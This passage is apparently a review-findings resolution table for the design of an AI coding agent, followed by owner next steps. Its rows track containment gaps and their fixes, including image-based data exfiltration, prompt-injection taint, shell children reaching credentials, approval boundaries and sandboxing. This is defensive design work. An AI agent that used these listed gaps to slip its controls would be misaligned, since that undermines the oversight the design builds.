| R0.17 | Shell argv ambiguity | Resolved | run_command argv, shell:false; M2 test |
| R0.18 | T3 workflow count 28 | Resolved | Corrected to 29 with method; re-verify before citing |
| R0.19 | Budget calibration before measurement | Resolved | Provisional caps; M0 calibration; ratchet |
| R1.0 | Approval isolation not a real boundary | Resolved | ADR-105 second origin, nonce POST, tests (a)-(e) |
| R1.1 | Zero-click image exfiltration | Resolved | Same as R0.9 |
| R1.2 | Taint too narrow | Resolved | T1 task-scoped sticky; ADR-115 |
| R1.3 | Execution-sensitive paths auto-writable | Resolved | Always-carded list; G4 |
| R1.4 | git_read not a closed argv set | Resolved | G3 schema and flag denial |
| R1.5 | Shell children escape controls | Deferred | Argv, env, cwd, redaction in M2; sandbox M3; ADR-119 |
| R1.6 | "Server only holder" claim false | Resolved | ADR-106 reworded; residual stated |
| R1.7 | web_fetch has no target deny list | Resolved | Section 8; ADR-113 |
| R1.8 | Undo and journal underspecified | Resolved | Section 6 undo; location; ADR-119 residual |
| R1.9 | No decision audit | Resolved | ADR-118 decision log in M2 |
| R1.10 | Gate purity vs containment | Resolved | Gate takes resolved path; fd-based open |
| R1.11 | Corpus has no expected-outcome schema | Resolved | M1 corpus schema (input, expected, fixture, check) |
| R1.12 | Data egress and routing not disclosed | Resolved | Same as R0.11 |
| R1.13 | gh CLI path contradicts MVP | Resolved | gh only as carded run_command from M2 |
| R1.14 | Per-launch token transport unspecified | Resolved | D3; no token in query string; SSE via cookie |
| R2.0 | Undeclared ZCode parity gaps | Resolved | Section 14 rows |
| R2.1 | No way to run code in MVP | Resolved | run_command M2, carded |
| R2.2 | UI unsized | Deferred | Sizing at M0 exit; total excludes UI |
| R2.3 | Task persistence ambiguous | Resolved | Task JSON M1; restore; one running task |
| R2.4 | Context management missing | Resolved | Section 6 limits; calibrate in M1 dogfood |
| R2.5 | Autonomous contradicts injection claim | Resolved | T4 recommendation; ADR-115 owner |
| R2.6 | Gate and approval code boundary, not process | Resolved | Stated in section 6; ADR-105 residual |
| R2.7 | Per-launch token has no mechanism | Resolved | D3 exchange |
| R2.8 | Release path conflicts with CI cap | Deferred | M4; owner decides workflow and label |
| R2.9 | Patch and runtime budgets gameable | Resolved | Rules 1, 7, 20-23 |
| R2.10 | Undo scope incomplete | Resolved | Same as R0.13 |
| R2.11 | Inference onboarding undefined | Resolved | Console key step; paste; section 5 |
| R2.12 | Inference gates inconsistent | Resolved | M1 exit: PR1 and PR2 live; 5 keys |
| R2.13 | No fallback if G1 fails | Resolved | Trigger set; model name is owner (13.6) |
| R2.14 | T3 counts partly off | Resolved | 29 workflows; method stated; re-verify |
| R3.0 | Agent traffic bypasses neuron budget | Deferred | PR1 (blocks dogfood beyond owner); operator |
| R3.1 | AGENT_DAILY_LIMIT not per key | Resolved | Per-key lowering dropped; 5 keys; PR5 optional |
| R3.2 | Per-key not per-person; open sign-in | Deferred | ALLOWED_LOGINS, maxActiveKeys: owner (13.9) |
| R3.3 | Silent OpenRouter fallback | Resolved | Unset (global, owner); PR6; ADR-120 |
| R3.4 | G1 cannot test real streaming | Deferred | Measured thresholds only; real streaming is a future ask |
| R3.5 | Output and timeout limits missing | Resolved | max_tokens 1-1024; truncated calls rejected |
| R3.6 | Client ceiling presented as cost control | Resolved | Relabelled UX guardrail; server caps are limits |
| R4.0 | Taint contradicts M2 exit | Resolved | T1-T5 |
| R4.1 | Repo-controlled git execution in Plan | Resolved | G1-G2; tests (a), (b) |
| R4.2 | Approved shell children reach credentials | Deferred | ADR-119; M3 sandbox decision |
| R4.3 | Approval boundary not a process boundary | Resolved | Origin split; code boundary stated; ADR-105 residual |
| R4.4 | Remote images zero-click egress | Resolved | Same as R0.9 |
| R4.5 | Silent model change via OpenRouter | Resolved | Same as R3.3 |
| R4.6 | Dogfood cap cannot be configured | Resolved | 5 named keys by agreement; PR1, PR2 |
| R4.7 | Billing gate and budget unit dropped | Deferred | Owner (13.5); unit is client-counted tokens |
| R4.8 | Output truncation unhandled | Resolved | Same as R3.5 |
| R4.9 | Streaming gate presence-only | Resolved | G1 thresholds (values owner) |
| R4.10 | No onboarding path to key | Resolved | Same as R2.11 |
| R4.11 | Feature parity removed silently | Resolved | Sections 3 and 14 |
| R4.12 | ADR-024 cited after withdrawal | Resolved | Section 14 rewritten; ADR-109 records live gaps |
| R4.13 | Cross-repo asks not filed; gates unowned | Deferred | File PR1-PR6 before M1 (owner action; not filed here) |
| R4.14 | Realpath containment TOCTOU | Resolved | fd-based open, O_NOFOLLOW (section 6) |
| R4.15 | No decision audit | Resolved | Same as R1.9 |
| R4.16 | Data-flow disclosure missing; secret scan dropped | Resolved | M1 disclosure; ADR-117; no-send mode deferred |
| R4.17 | 60-case corpus has no oracle | Resolved | Same as R1.11; provider cassette in M0 |
| R4.18 | Internal numbers disagree | Resolved | Core 1,500 target / 2,000 cap; 900 retired; runtime 12 |
| R4.19 | Release integrity weaker than stated | Resolved | Signature required; checksum alone rejected; see R0.6 |
| R4.20 | Section 14 misses many v0.2 and v0.3 items | Resolved | This table covers all 79 |
| R4.21 | Owner blockers open | Deferred | Section 13 (staffing, visibility, test costing) |

Next steps (owner): decide items in section 13, then file PR1 to PR6 issues on flisk-sh/flisk-inference and re-run the five reviewers against v0.4. Note: a session hand-off call was denied by the auto-mode classifier; it was not needed and was not retried. Nothing else was blocked.